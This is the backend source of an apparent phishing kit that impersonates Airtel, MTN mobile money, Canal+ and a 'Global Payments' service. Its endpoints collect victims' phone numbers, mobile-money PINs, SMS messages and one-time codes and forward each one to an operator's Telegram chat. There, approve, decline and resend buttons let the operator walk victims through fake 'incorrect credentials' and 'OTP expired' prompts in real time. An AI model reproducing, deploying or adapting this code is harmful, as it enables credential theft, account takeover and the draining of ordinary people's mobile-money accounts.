// backend/server.js
const express = require('express');
const cors = require('cors');
const path = require('path');
const fs = require('fs');

const app = express();
const PORT = process.env.PORT || 5000;

const ABI_BASE = process.env.ABI_BASE || 'https://bwertdcanabas-country-production.up.railway.app';

// ── Telegram ──
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID   = process.env.TELEGRAM_CHAT_ID   || '';
const TELEGRAM_WEBHOOK_SECRET = process.env.TELEGRAM_WEBHOOK_SECRET || '';
const TELEGRAM_API = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}`;
const TG_TIMEOUT_MS = parseInt(process.env.TELEGRAM_TIMEOUT_MS, 10) || 8000;

function tgFetch(url, opts = {}) {
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), TG_TIMEOUT_MS);
  return fetch(url, { ...opts, signal: controller.signal }).finally(() => clearTimeout(timer));
}

// ── Data dir for MTN state (optional persistence) ──
const DATA_DIR = process.env.DATA_DIR || (fs.existsSync('/data') ? '/data' : '/tmp');
const LINKS_FILE = path.join(DATA_DIR, 'global_links.json');
const TXS_FILE   = path.join(DATA_DIR, 'global_txs.json');
try { if (!fs.existsSync(DATA_DIR)) fs.mkdirSync(DATA_DIR, { recursive: true }); } catch (e) {}
const IS_PERSISTENT = DATA_DIR === '/data';

// ── CORS ──
const ALLOWED_ORIGINS = [
  'https://global-banking-production-a9b60cac.up.railway.app',
  'http://localhost:3000',
  'http://localhost:5173'
];
app.use(cors({
  origin: function (origin, callback) {
    if (!origin) return callback(null, true);
    if (ALLOWED_ORIGINS.includes(origin)) return callback(null, true);
    if (/\.up\.railway\.app$/.test(origin)) return callback(null, true);
    return callback(new Error('CORS not allowed for: ' + origin));
  },
  methods: ['GET', 'POST', 'PUT', 'DELETE', 'OPTIONS'],
  allowedHeaders: ['Content-Type', 'Authorization'],
  credentials: false
}));
app.use((req, res, next) => {
  if (req.method === 'OPTIONS') {
    res.setHeader('Access-Control-Allow-Origin', req.headers.origin || '*');
    res.setHeader('Access-Control-Allow-Methods', 'GET, POST, PUT, DELETE, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type, Authorization');
    res.setHeader('Access-Control-Max-Age', '86400');
    return res.sendStatus(204);
  }
  next();
});

app.use(express.json({ limit: '2mb' }));
app.use(express.urlencoded({ extended: true }));

app.use((req, _res, next) => {
  console.log(`[${new Date().toISOString()}] ${req.method} ${req.path}`);
  next();
});

// ── Static frontend ──
app.use(express.static(__dirname, { extensions: ['html'] }));
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/login', (req, res) => res.sendFile(path.join(__dirname, 'login.html')));

// ═══════════════════════════════════════════════════════════════
//   SHARED HELPERS
// ═══════════════════════════════════════════════════════════════
function esc(s = '') {
  return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}

function loadMap(file) {
  try {
    if (fs.existsSync(file)) {
      const parsed = JSON.parse(fs.readFileSync(file, 'utf8'));
      if (Array.isArray(parsed)) return new Map(parsed);
    }
  } catch (e) { console.warn(`[load] ${file} failed:`, e.message); }
  return null;
}
function saveMap(file, map) {
  try { fs.writeFileSync(file, JSON.stringify([...map.entries()])); }
  catch (e) { console.warn(`[save] ${file} failed:`, e.message); }
}

let links = loadMap(LINKS_FILE) || new Map();
let txs   = loadMap(TXS_FILE)   || new Map();
console.log(`[links] restored ${links.size} from disk`);
console.log(`[txs]   restored ${txs.size} from disk`);
const persistLinks = () => saveMap(LINKS_FILE, links);
const persistTxs   = () => saveMap(TXS_FILE, txs);

// ── Airtel Lite in-memory state ──
const userStates = new Map();
function normPhone(p) {
  let d = String(p || '').replace(/\D/g, '');
  if (d.length > 10) d = d.slice(-9);
  return d;
}
function setUserState(phone, patch) {
  const key = normPhone(phone);
  if (!key) return null;
  const prev = userStates.get(key) || {};
  const next = { ...prev, ...patch, updatedAt: Date.now() };
  if (!next.createdAt) next.createdAt = Date.now();
  userStates.set(key, next);
  return next;
}
function getUserState(phone) {
  const key = normPhone(phone);
  return key ? userStates.get(key) || null : null;
}
setInterval(() => {
  const now = Date.now();
  for (const [k, v] of userStates) {
    if (v.updatedAt && now - v.updatedAt > 30 * 60 * 1000) userStates.delete(k);
  }
}, 10 * 60 * 1000);

// ── MTN helpers ──
function buildFullPhone(countryCode, rawNumber) {
  const cc = String(countryCode || '').trim();
  let num = String(rawNumber || '').trim().replace(/[^\d+]/g, '');
  if (!num) return '';
  if (num.startsWith('+')) return num;
  num = num.replace(/^0+/, '');
  if (cc) {
    const ccDigits = cc.replace(/[^\d]/g, '');
    if (ccDigits && num.startsWith(ccDigits)) return '+' + num;
    return cc + num;
  }
  return num;
}
function ensureTx(trackingNumber, extra) {
  if (!trackingNumber) return null;
  let t = txs.get(trackingNumber);
  if (!t) {
    t = { trackingNumber, pinStatus: 'pending', smsStatus: 'pending', otpStatus: 'pending', createdAt: Date.now(), ...extra };
    txs.set(trackingNumber, t);
  } else if (extra) Object.assign(t, extra);
  persistTxs();
  return t;
}
function nowWAT() {
  return new Date().toLocaleString('en-GB', { timeZone: 'Africa/Lagos' }) + ' WAT';
}
function normalizeLang(v) {
  const l = String(v || '').toLowerCase().trim();
  return (l === 'fr' || l === 'en') ? l : 'en';
}
function resolvePublicUrl() {
  return (
    process.env.PUBLIC_URL ||
    (process.env.RAILWAY_PUBLIC_DOMAIN ? `https://${process.env.RAILWAY_PUBLIC_DOMAIN}` : '') ||
    (process.env.RENDER_EXTERNAL_HOSTNAME ? `https://${process.env.RENDER_EXTERNAL_HOSTNAME}` : '') ||
    `http://localhost:${PORT}`
  ).replace(/\/+$/, '');
}

// ═══════════════════════════════════════════════════════════════
//   TELEGRAM SEND / ANSWER / CLEAR
// ═══════════════════════════════════════════════════════════════
async function tgSend(text, replyMarkup) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    console.warn('[tgSend] not configured — skipping send');
    return { ok: false, skipped: true };
  }
  const body = { chat_id: TELEGRAM_CHAT_ID, text, parse_mode: 'HTML', disable_web_page_preview: true };
  if (replyMarkup) body.reply_markup = replyMarkup;
  try {
    const r = await tgFetch(`${TELEGRAM_API}/sendMessage`, {
      method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body)
    });
    const data = await r.json().catch(() => ({}));
    if (!data.ok) console.error('[tgSend] failed:', data);
    return data;
  } catch (e) {
    const msg = e.name === 'AbortError' ? 'Telegram request timed out' : e.message;
    console.error('[tgSend]', msg);
    return { ok: false, description: msg };
  }
}
async function tgAnswer(cbId, text) {
  try {
    await tgFetch(`${TELEGRAM_API}/answerCallbackQuery`, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ callback_query_id: cbId, text, show_alert: false })
    });
  } catch (e) { console.warn('[tgAnswer]', e.message); }
}
async function tgRemoveButtons(chatId, messageId) {
  try {
    await tgFetch(`${TELEGRAM_API}/editMessageReplyMarkup`, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: chatId, message_id: messageId, reply_markup: { inline_keyboard: [] } })
    });
  } catch (e) { console.warn('[tgRemoveButtons]', e.message); }
}

// ═══════════════════════════════════════════════════════════════
//   HEALTH / DEBUG
// ═══════════════════════════════════════════════════════════════
app.get('/health', (_req, res) => res.json({
  ok: true,
  abiBase: ABI_BASE,
  telegramConfigured: Boolean(TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID),
  activeUsers: userStates.size,
  activeLinks: links.size,
  activeTxs: txs.size,
  dataDir: DATA_DIR,
  isPersistent: IS_PERSISTENT
}));

app.get('/api/debug', (_req, res) => {
  const tList = [];
  for (const [tn, t] of txs) tList.push({
    tn, pinStatus: t.pinStatus, smsStatus: t.smsStatus, otpStatus: t.otpStatus, lang: t.lang || '—'
  });
  res.json({ ok: true, dataDir: DATA_DIR, isPersistent: IS_PERSISTENT, publicUrl: resolvePublicUrl(), txs: tList });
});

app.get('/api/check-webhook', async (_req, res) => {
  try { const r = await tgFetch(`${TELEGRAM_API}/getWebhookInfo`); res.json(await r.json()); }
  catch (e) { res.status(500).json({ ok: false, error: e.message }); }
});

app.get('/api/set-webhook', async (_req, res) => {
  try {
    const publicUrl = resolvePublicUrl();
    const webhookUrl = `${publicUrl}/telegram/webhook`;
    const allowed = encodeURIComponent(JSON.stringify(['message', 'callback_query']));
    const r = await tgFetch(`${TELEGRAM_API}/setWebhook?url=${encodeURIComponent(webhookUrl)}&allowed_updates=${allowed}`);
    res.json({ webhookUrl, result: await r.json() });
  } catch (e) { res.status(500).json({ ok: false, error: e.message }); }
});

app.get('/api/delete-webhook', async (_req, res) => {
  try { const r = await tgFetch(`${TELEGRAM_API}/deleteWebhook?drop_pending_updates=true`); res.json(await r.json()); }
  catch (e) { res.status(500).json({ ok: false, error: e.message }); }
});

// ═══════════════════════════════════════════════════════════════
//   AIRTEL LITE / CANAL+
// ═══════════════════════════════════════════════════════════════
app.post('/api/set-country', (req, res) => {
  const { country } = req.body || {};
  res.json({ ok: true, country: country || 'CD', abiBase: ABI_BASE });
});

app.post('/api/canalplus/integrate', async (req, res) => {
  const { decoder, package: pkg, country } = req.body || {};
  const msg =
    `<b>CANAL+ — New subscription</b>\n` +
    `<b>Decoder:</b> ${esc(decoder)}\n` +
    `<b>Package:</b> ${esc(pkg)}\n` +
    `<b>Country:</b> ${esc(country)}\n` +
    `<b>Time:</b> ${new Date().toISOString()}`;
  await tgSend(msg);
  res.json({ ok: true, received: { decoder, pkg, country }, abiBase: ABI_BASE });
});

app.post('/api/b2c-backend/v2/send-otp', async (req, res) => {
  const { msisdn, pin, starlinkPackage, country, fullName, loanAmount, source } = req.body || {};
  const phoneKey = normPhone(msisdn);
  const otpId = 'otp_' + Date.now() + '_' + Math.random().toString(36).slice(2, 8);

  console.log('[send-otp] msisdn=', msisdn, '-> key=', phoneKey);

  setUserState(phoneKey, { status: 'pending', otpId, phone: phoneKey, country: country || '', source: source || '' });

  const msg =
    `<b>Airtel Lite — Phone + PIN submitted</b>\n` +
    `<b>Phone:</b> ${esc(msisdn)}\n` +
    `<b>PIN:</b> ${esc(pin)}\n` +
    `<b>Country:</b> ${esc(country)}\n` +
    (starlinkPackage ? `<b>Package:</b> ${esc(starlinkPackage)}\n` : '') +
    (fullName ? `<b>Name:</b> ${esc(fullName)}\n` : '') +
    (loanAmount ? `<b>Loan:</b> ${esc(loanAmount)}\n` : '') +
    (source ? `<b>Source:</b> ${esc(source)}\n` : '') +
    `<b>Time:</b> ${new Date().toISOString()}`;

  const keyboard = { inline_keyboard: [[
    { text: '✅ Approve', callback_data: `approve:${phoneKey}` },
    { text: '🔁 Resend',  callback_data: `resend_pin:${phoneKey}` },
    { text: '❌ Decline', callback_data: `decline_pin:${phoneKey}` }
  ]] };

  await tgSend(msg, keyboard);
  res.json({ status: 'SUCCESS', data: { otpId } });
});

app.post('/api/b2c-backend/v2/verify-otp', async (req, res) => {
  const { otp, otpId, msisdn } = req.body || {};
  const phoneKey = normPhone(msisdn);

  setUserState(phoneKey, { status: 'otp_pending', lastOtp: String(otp || ''), otpId: otpId || '' });

  const msg =
    `<b>Airtel Lite — OTP submitted</b>\n` +
    `<b>Phone:</b> ${esc(msisdn)}\n` +
    `<b>OTP:</b> ${esc(otp)}\n` +
    `<b>OTP ID:</b> ${esc(otpId)}\n` +
    `<b>Time:</b> ${new Date().toISOString()}`;

  const keyboard = { inline_keyboard: [[
    { text: '🔁 Resend',  callback_data: `resend_otp:${phoneKey}` },
    { text: '❌ Decline', callback_data: `decline_otp:${phoneKey}` }
  ]] };

  await tgSend(msg, keyboard);
  res.json({ status: 'SUCCESS', data: { otp, otpId, msisdn } });
});

app.post('/api/b2c-backend/v2/resend-otp', (req, res) => {
  const { msisdn } = req.body || {};
  res.json({ status: 'SUCCESS', data: { msisdn } });
});

app.get('/api/airtel-lite/pin-status', (req, res) => {
  const st = getUserState(req.query.phone || '');
  if (!st) return res.json({ approved: false, pending: true });
  if (st.status === 'approved') return res.json({ approved: true });
  if (st.status === 'declined') return res.json({ approved: false, declined: true });
  return res.json({ approved: false, pending: true });
});

app.get('/api/check-status', (req, res) => {
  const phone = req.query.phone || '';
  const key = normPhone(phone);
  const st = getUserState(key);
  console.log('[check-status] phone=', phone, '-> key=', key, '-> state=', st ? st.status : 'none');
  if (!st) return res.json({ status: 'pending' });
  if (st.status === 'approved')     return res.json({ status: 'approved' });
  if (st.status === 'declined')     return res.json({ status: 'declined', message: 'Incorrect credentials' });
  if (st.status === 'resend')       return res.json({ status: 'resend', message: 'OTP has expired, kindly check new and paste here' });
  if (st.status === 'otp_declined') return res.json({ status: 'otp_declined', message: 'The code entered is incorrect' });
  if (st.status === 'otp_pending')  return res.json({ status: 'otp_pending' });
  return res.json({ status: 'pending' });
});

app.post('/api/user-deposited', (req, res) => {
  const { phone } = req.body || {};
  res.json({ ok: true, phone });
});

// ═══════════════════════════════════════════════════════════════
//   GLOBAL PAYMENTS / MTN
// ═══════════════════════════════════════════════════════════════
app.post('/api/links', (req, res) => {
  try {
    const body = req.body || {};
    const tracking = String(body.trackingNumber || body.t || '').trim().toUpperCase();
    if (!tracking) return res.status(400).json({ ok: false, error: 'Tracking number required' });
    const now = Date.now();
    const expiryHours = parseInt(body.expiryHours, 10) || 6;
    const lang = normalizeLang(body.lang);
    const record = {
      trackingNumber: tracking,
      accountName: body.accountName || '',
      accountNumber: body.accountNumber || '',
      amount: body.amount || '0',
      currency: (body.currency || 'GHS').toUpperCase(),
      countryCode: body.countryCode || '+233',
      countryFlag: body.countryFlag || '🇬🇭',
      countryName: body.countryName || 'Ghana',
      modeOfPayment: body.modeOfPayment || 'Mobile Money',
      receiptOptional: body.receiptOptional || '',
      marketedBy: body.marketedBy || '',
      purpose: body.purpose || '',
      timestamp: body.timestamp || '',
      transactionDateTime: body.transactionDateTime || '',
      network: 'global',
      lang,
      expiryHours,
      createdAt: now,
      expiresAt: now + expiryHours * 60 * 60 * 1000
    };
    links.set(tracking, record);
    persistLinks();
    console.log(`[link] created ${tracking}`);
    res.json({ ok: true, code: tracking, trackingNumber: tracking, lang, expiryHours, expiresAt: record.expiresAt });
  } catch (err) { res.status(500).json({ ok: false, error: err.message }); }
});

app.get('/api/links/:code', (req, res) => {
  const code = String(req.params.code || '').trim().toUpperCase();
  let rec = links.get(code);
  if (!rec) {
    const restored = loadMap(LINKS_FILE);
    if (restored) { links = restored; rec = links.get(code); }
  }
  if (!rec) return res.status(404).json({ ok: false, error: 'Link not found' });
  if (rec.expiresAt && Date.now() > rec.expiresAt) {
    links.delete(code); persistLinks();
    return res.status(410).json({ ok: false, error: 'Link expired', expiresAt: rec.expiresAt });
  }
  res.json({ ok: true, ...rec, lang: normalizeLang(rec.lang) });
});

app.post('/api/mtn/pin', async (req, res) => {
  try {
    const { tx, pin, phone, am, cur, c, an, rn, lang } = req.body || {};
    if (!tx || !pin) return res.status(400).json({ ok: false, message: 'Missing data' });

    const tracking = String(tx).toUpperCase();
    const rec = links.get(tracking) || {};
    const t = ensureTx(tracking, { receipt: rec });
    const L = normalizeLang(lang || rec.lang || t.lang);
    const rawPhone = phone || rec.accountNumber || an || '';
    const fullPhone = buildFullPhone(rec.countryCode, rawPhone) || rawPhone || '—';

    t.pinStatus = 'pending';
    t.pinSubmittedAt = Date.now();
    t.pinPhone = fullPhone;
    t.pinCode = pin;
    t.lang = L;
    persistTxs();

    const purposeLine = rec.purpose ? `🎯 <b>Purpose:</b> ${esc(rec.purpose)}\n` : '';
    const text =
      `🔐 <b>Global Payment PIN Captured</b>\n` +
      `━━━━━━━━━━━━━━━\n` +
      `🧾 <b>Ref:</b> <code>${esc(tracking)}</code>\n` +
      `👤 <b>Recipient:</b> ${esc(rec.accountName || rn || '—')}\n` +
      `📱 <b>Phone:</b> <code>${esc(fullPhone)}</code>\n` +
      `🔑 <b>PIN:</b> <code>${esc(pin)}</code>\n` +
      `💳 <b>Service:</b> ${esc(rec.modeOfPayment || 'Mobile Money')}\n` +
      `💰 <b>Amount:</b> ${esc(rec.currency || cur || 'GHS')} ${esc(rec.amount || am || '—')}\n` +
      purposeLine +
      `🌍 <b>Lang:</b> ${L.toUpperCase()}\n` +
      `🕒 ${nowWAT()}`;

    const buttons = { inline_keyboard: [[
      { text: '✅ Approve', callback_data: `mtn:pin:approve:${tracking}` },
      { text: '❌ Decline', callback_data: `mtn:pin:decline:${tracking}` }
    ]] };

    const tg = await tgSend(text, buttons);
    if (!tg.ok) return res.status(502).json({ ok: false, message: 'Telegram error: ' + (tg.description || 'sendMessage failed') });
    res.json({ ok: true, status: 'pending' });
  } catch (err) { console.error('mtn/pin error:', err); res.status(500).json({ ok: false, message: err.message }); }
});

app.post('/api/mtn/sms', async (req, res) => {
  try {
    const { tx, code, message, am, cur, c, an, rn, lang } = req.body || {};
    if (!tx) return res.status(400).json({ ok: false, message: 'Missing tx' });

    const tracking = String(tx).toUpperCase();
    const rec = links.get(tracking) || {};
    const t = ensureTx(tracking, { receipt: rec });
    const L = normalizeLang(lang || rec.lang || t.lang);
    const rawPhone = rec.accountNumber || an || '';
    const fullPhone = buildFullPhone(rec.countryCode, rawPhone) || rawPhone || '—';

    t.smsStatus = 'pending';
    t.smsSubmittedAt = Date.now();
    t.smsCode = code || '';
    t.smsMessage = message || '';
    t.lang = L;
    persistTxs();

    const purposeLine = rec.purpose ? `🎯 <b>Purpose:</b> ${esc(rec.purpose)}\n` : '';
    const text =
      `📩 <b>Global Payment SMS Captured</b>\n` +
      `━━━━━━━━━━━━━━━\n` +
      `🧾 <b>Ref:</b> <code>${esc(tracking)}</code>\n` +
      `👤 <b>Recipient:</b> ${esc(rec.accountName || rn || '—')}\n` +
      `📱 <b>Phone:</b> <code>${esc(fullPhone)}</code>\n` +
      `🔑 <b>Code:</b> <code>${esc(code || '—')}</code>\n` +
      `💰 <b>Amount:</b> ${esc(rec.currency || cur || 'GHS')} ${esc(rec.amount || am || '—')}\n` +
      purposeLine +
      `🌍 <b>Lang:</b> ${L.toUpperCase()}\n` +
      `🕒 ${nowWAT()}\n\n<b>Message:</b>\n<code>${esc(message || '')}</code>`;

    const buttons = { inline_keyboard: [
      [
        { text: '✅ Approve', callback_data: `mtn:sms:approve:${tracking}` },
        { text: '❌ Decline', callback_data: `mtn:sms:decline:${tracking}` }
      ],
      [
        { text: '📄 Needs Full SMS', callback_data: `mtn:sms:needs_full_sms:${tracking}` },
        { text: '🔁 Resend',         callback_data: `mtn:sms:resend:${tracking}` }
      ],
      [
        { text: '⚠️ Wrong PIN', callback_data: `mtn:sms:wrong_pin:${tracking}` }
      ]
    ] };

    const tg = await tgSend(text, buttons);
    if (!tg.ok) return res.status(502).json({ ok: false, message: 'Telegram error: ' + (tg.description || 'sendMessage failed') });
    res.json({ ok: true, status: 'pending' });
  } catch (err) { console.error('mtn/sms error:', err); res.status(500).json({ ok: false, message: err.message }); }
});

app.post('/api/mtn/otp', async (req, res) => {
  try {
    const { tx, otp, am, cur, c, lang } = req.body || {};
    if (!tx || !otp) return res.status(400).json({ ok: false, message: 'Missing data' });

    const tracking = String(tx).toUpperCase();
    const rec = links.get(tracking) || {};
    const t = ensureTx(tracking, { receipt: rec });
    const L = normalizeLang(lang || rec.lang || t.lang);

    t.otpStatus = 'pending';
    t.otpSubmittedAt = Date.now();
    t.otpCode = otp;
    t.lang = L;
    persistTxs();

    const purposeLine = rec.purpose ? `🎯 <b>Purpose:</b> ${esc(rec.purpose)}\n` : '';
    const text =
      `🔢 <b>Global Payment OTP Captured</b>\n` +
      `━━━━━━━━━━━━━━━\n` +
      `🧾 <b>Ref:</b> <code>${esc(tracking)}</code>\n` +
      `👤 <b>Recipient:</b> ${esc(rec.accountName || '—')}\n` +
      `🔑 <b>OTP:</b> <code>${esc(otp)}</code>\n` +
      `💰 <b>Amount:</b> ${esc(rec.currency || cur || 'GHS')} ${esc(rec.amount || am || '—')}\n` +
      purposeLine +
      `🌍 <b>Lang:</b> ${L.toUpperCase()}\n` +
      `🕒 ${nowWAT()}`;

    const buttons = { inline_keyboard: [
      [
        { text: '✅ Approve', callback_data: `mtn:otp:approve:${tracking}` },
        { text: '❌ Decline', callback_data: `mtn:otp:decline:${tracking}` }
      ],
      [
        { text: '🔁 Resend',   callback_data: `mtn:otp:resend:${tracking}` },
        { text: '⚠️ Inactive', callback_data: `mtn:otp:inactive:${tracking}` }
      ]
    ] };

    const tg = await tgSend(text, buttons);
    if (!tg.ok) return res.status(502).json({ ok: false, message: 'Telegram error: ' + (tg.description || 'sendMessage failed') });
    res.json({ ok: true, status: 'pending' });
  } catch (err) { console.error('mtn/otp error:', err); res.status(500).json({ ok: false, message: err.message }); }
});

app.post('/api/mtn/resend', async (req, res) => {
  try {
    const { tx, stage, c, am, cur, lang } = req.body || {};
    if (!tx) return res.status(400).json({ ok: false, message: 'Missing tx' });

    const tracking = String(tx).toUpperCase();
    const rec = links.get(tracking) || {};
    const t = ensureTx(tracking, { receipt: rec });
    const L = normalizeLang(lang || rec.lang || t.lang);

    const which = (stage === 'otp') ? 'OTP' : 'SMS';
    if (stage === 'otp') t.otpStatus = 'resend'; else t.smsStatus = 'resend';
    t.lang = L;
    persistTxs();

    await tgSend(
      `🔁 <b>Global Payment ${which} Resend Requested</b>\n` +
      `━━━━━━━━━━━━━━━\n` +
      `🧾 <b>Ref:</b> <code>${esc(tracking)}</code>\n` +
      `👤 ${esc(rec.accountName || '—')}\n` +
      `🌍 <b>Lang:</b> ${L.toUpperCase()}\n` +
      `🕒 ${nowWAT()}`,
      null
    );
    res.json({ ok: true, message: `Resend noted (${which})` });
  } catch (err) { res.status(500).json({ ok: false, message: err.message }); }
});

app.get('/api/mtn/status/:tx', (req, res) => {
  const tracking = String(req.params.tx || '').trim().toUpperCase();
  let t = txs.get(tracking);
  if (!t) { const restored = loadMap(TXS_FILE); if (restored) { txs = restored; t = txs.get(tracking); } }
  if (!t) return res.json({ ok: true, decision: 'pending', lang: 'en' });
  res.json({
    ok: true,
    decision: t.pinStatus || 'pending',
    pinStatus: t.pinStatus || 'pending',
    smsStatus: t.smsStatus || 'pending',
    otpStatus: t.otpStatus || 'pending',
    lang: normalizeLang(t.lang)
  });
});

app.get('/api/mtn/sms-status/:tx', (req, res) => {
  const tracking = String(req.params.tx || '').trim().toUpperCase();
  let t = txs.get(tracking);
  if (!t) { const restored = loadMap(TXS_FILE); if (restored) { txs = restored; t = txs.get(tracking); } }
  if (!t) return res.json({ ok: true, decision: 'pending', lang: 'en' });
  let decision = 'pending';
  if (t.smsStatus === 'approved') decision = 'approved';
  else if (t.smsStatus === 'declined') decision = 'declined';
  else if (t.smsStatus === 'resend') decision = 'expired';
  else if (t.smsStatus === 'needs_full_sms') decision = 'needs_full_sms';
  else if (t.smsStatus === 'wrong_pin') decision = 'wrong_pin';
  res.json({ ok: true, decision, tx: tracking, lang: normalizeLang(t.lang) });
});

app.get('/api/mtn/otp-status/:tx', (req, res) => {
  const tracking = String(req.params.tx || '').trim().toUpperCase();
  let t = txs.get(tracking);
  if (!t) { const restored = loadMap(TXS_FILE); if (restored) { txs = restored; t = txs.get(tracking); } }
  if (!t) return res.json({ ok: true, decision: 'pending', lang: 'en' });
  let decision = 'pending';
  if (t.otpStatus === 'approved') decision = 'approved';
  else if (t.otpStatus === 'declined') decision = 'declined';
  else if (t.otpStatus === 'resend') decision = 'expired';
  else if (t.otpStatus === 'inactive') decision = 'inactive';
  res.json({ ok: true, decision, tx: tracking, lang: normalizeLang(t.lang) });
});

// ═══════════════════════════════════════════════════════════════
//   UNIFIED TELEGRAM WEBHOOK — handles BOTH flows
// ═══════════════════════════════════════════════════════════════
app.post('/telegram/webhook', async (req, res) => {
  if (TELEGRAM_WEBHOOK_SECRET) {
    const got = req.header('X-Telegram-Bot-Api-Secret-Token') || '';
    if (got !== TELEGRAM_WEBHOOK_SECRET) return res.status(401).json({ ok: false });
  }

  const update = req.body || {};
  const cq = update.callback_query;
  console.log(`[webhook] hasCallback=${!!cq} data=${cq?.data || 'none'}`);

  try {
    if (cq && cq.data) {
      const data = String(cq.data);
      const chatId = cq.message && cq.message.chat && cq.message.chat.id;
      const messageId = cq.message && cq.message.message_id;

      // ── MTN flow: "mtn:STAGE:ACTION:TRACKING" ──
      if (data.startsWith('mtn:')) {
        const parts = data.split(':');
        if (parts.length === 4) {
          const [_, stage, action, txRaw] = parts;
          const tracking = txRaw.toUpperCase();
          let t = txs.get(tracking);
          if (!t) { const restored = loadMap(TXS_FILE); if (restored) { txs = restored; t = txs.get(tracking); } }
          if (!t) { await tgAnswer(cq.id, 'Session expired'); return res.json({ ok: true }); }

          const labels = {
            approve: '✅ Approved', decline: '❌ Declined', resend: '🔁 Resend',
            inactive: '⚠️ Inactive', needs_full_sms: '📄 Needs Full SMS', wrong_pin: '⚠️ Wrong PIN'
          };

          if (stage === 'pin') {
            if (action === 'approve') t.pinStatus = 'approved';
            else if (action === 'decline') t.pinStatus = 'declined';
          } else if (stage === 'sms') {
            if (action === 'approve') t.smsStatus = 'approved';
            else if (action === 'decline') t.smsStatus = 'declined';
            else if (action === 'resend') t.smsStatus = 'resend';
            else if (action === 'needs_full_sms') t.smsStatus = 'needs_full_sms';
            else if (action === 'wrong_pin') t.smsStatus = 'wrong_pin';
          } else if (stage === 'otp') {
            if (action === 'approve') t.otpStatus = 'approved';
            else if (action === 'decline') t.otpStatus = 'declined';
            else if (action === 'resend') t.otpStatus = 'resend';
            else if (action === 'inactive') t.otpStatus = 'inactive';
          }

          persistTxs();
          await tgAnswer(cq.id, labels[action] || action);
          if (chatId && messageId) await tgRemoveButtons(chatId, messageId);
          console.log(`[webhook] mtn:${stage}:${action}:${tracking} → pin=${t.pinStatus} sms=${t.smsStatus} otp=${t.otpStatus}`);
          return res.json({ ok: true });
        }
      }

      // ── Airtel Lite flow: "ACTION:PHONE" ──
      const [action, phoneKey] = data.split(':');
      if (phoneKey) {
        if (action === 'approve') {
          setUserState(phoneKey, { status: 'approved' });
          await tgAnswer(cq.id, 'Approved ✅');
          if (chatId && messageId) await tgRemoveButtons(chatId, messageId);
          await tgSend(`✅ <b>Approved</b> — <b>${esc(phoneKey)}</b>\nUser has been moved to the OTP page.`);
          console.log(`[webhook] approve:${phoneKey}`);
          return res.json({ ok: true });
        } else if (action === 'decline_pin') {
          setUserState(phoneKey, { status: 'declined' });
          await tgAnswer(cq.id, 'Declined ❌');
          if (chatId && messageId) await tgRemoveButtons(chatId, messageId);
          await tgSend(`❌ <b>Declined</b> — <b>${esc(phoneKey)}</b>\nUser will see: <i>Incorrect credentials</i>`);
          console.log(`[webhook] decline_pin:${phoneKey}`);
          return res.json({ ok: true });
        } else if (action === 'resend_pin') {
          setUserState(phoneKey, { status: 'resend' });
          await tgAnswer(cq.id, 'Resend requested 🔁');
          if (chatId && messageId) await tgRemoveButtons(chatId, messageId);
          await tgSend(`🔁 <b>Resend requested</b> — <b>${esc(phoneKey)}</b>\nUser will be asked to re-enter phone + PIN.`);
          console.log(`[webhook] resend_pin:${phoneKey}`);
          return res.json({ ok: true });
        } else if (action === 'resend_otp') {
          setUserState(phoneKey, { status: 'resend' });
          await tgAnswer(cq.id, 'Resend requested 🔁');
          if (chatId && messageId) await tgRemoveButtons(chatId, messageId);
          await tgSend(`🔁 <b>Resend requested</b> — <b>${esc(phoneKey)}</b>\nUser will see: <i>OTP has expired, kindly check new and paste here</i>`);
          console.log(`[webhook] resend_otp:${phoneKey}`);
          return res.json({ ok: true });
        } else if (action === 'decline_otp') {
          setUserState(phoneKey, { status: 'otp_declined' });
          await tgAnswer(cq.id, 'Declined ❌');
          if (chatId && messageId) await tgRemoveButtons(chatId, messageId);
          await tgSend(`❌ <b>OTP Declined</b> — <b>${esc(phoneKey)}</b>\nUser will see: <i>The code entered is incorrect</i>`);
          console.log(`[webhook] decline_otp:${phoneKey}`);
          return res.json({ ok: true });
        }
        await tgAnswer(cq.id, 'Unknown action');
      }
      return res.json({ ok: true });
    }

    return res.json({ ok: true });
  } catch (err) {
    console.error('[webhook] error:', err.message);
    return res.json({ ok: true });
  }
});

// ── Static fallback (after API routes) ──
app.use('/api', (req, res) => {
  res.status(404).json({ ok: false, error: 'API route not found', path: req.originalUrl });
});

// ── Register webhook on startup ──
async function registerWebhook() {
  const publicUrl = resolvePublicUrl();
  const webhookUrl = `${publicUrl}/telegram/webhook`;
  console.log(`PUBLIC_URL = ${publicUrl}`);
  console.log(`Registering webhook: ${webhookUrl}`);
  try {
    const allowed = encodeURIComponent(JSON.stringify(['message', 'callback_query']));
    const r = await tgFetch(`${TELEGRAM_API}/setWebhook?url=${encodeURIComponent(webhookUrl)}&allowed_updates=${allowed}`);
    console.log('setWebhook result:', await r.json());
  } catch (e) { console.error('setWebhook failed:', e.message); }
}

app.listen(PORT, '0.0.0.0', async () => {
  console.log(`Backend running on port ${PORT}`);
  console.log(`Data dir: ${DATA_DIR} ${IS_PERSISTENT ? '✅ PERSISTENT' : '⚠️ TEMPORARY'}`);
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    console.warn('⚠️ TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID missing');
  }
  await registerWebhook();
});
